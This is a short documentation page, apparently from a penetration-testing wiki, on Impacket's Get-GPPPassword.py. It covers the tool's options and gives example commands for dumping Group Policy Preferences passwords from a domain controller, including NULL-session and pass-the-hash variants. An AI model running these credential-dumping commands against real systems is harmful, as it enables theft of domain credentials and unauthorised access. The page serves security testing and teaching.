---
authors: ShutdownRepo
category: impacket
---

# Get-GPPPassword.py

[Get-GPPPassword.py](https://github.com/fortra/impacket/blob/master/examples/Get-GPPPassword.py) can be used to [dump Group Policy Preferences passwords](https://www.thehacker.recipes/ad/movement/credentials/dumping/group-policies-preferences). Unlike other similar tools, this utility doesn't mount the remote `SYSVOL` share from the DC, it uses streams instead to navigate the share and carve file contents.

## Commons

The required positional argument is `[[domain/]username[:password]@]<targetName or address>`, or `LOCAL` to parse a local file (e.g. `domain.local/user@dc01`, `domain/user:password@10.10.0.1`).

![](assets/impacket-positional-arg-with-target.png)
required positional argument format{.caption}

<!--@include: ./_auth-options.md-->

## Specificities

* `-target-ip`: IP address of the target machine. If omitted, the positional argument's target part is used. Useful when NetBIOS name resolution fails.
* `-port`: remote TCP port to connect to. Defaults to `445` (SMB).
* `-xmlfile`: the path to the local .xml file to parse
* `-share`: the name of the SMB share to search GPP passwords in. By default, this is set to `SYSVOL`.
* `-base-dir`: the directory to search in. By default, this is set to `/`. With a default value in -share, it makes the utility start the search in `\\target\SYSVOL\`.

```bash
# with a NULL session
Get-GPPPassword.py -no-pass 'DOMAIN_CONTROLLER'

# with cleartext credentials
Get-GPPPassword.py 'DOMAIN'/'USER':'PASSWORD'@'DOMAIN_CONTROLLER'

# pass-the-hash (with an NT hash)
Get-GPPPassword.py -hashes :'NThash' 'DOMAIN'/'USER':'PASSWORD'@'DOMAIN_CONTROLLER'

# parse a local file
Get-GPPPassword.py -xmlfile '/path/to/Policy.xml' 'LOCAL'
```
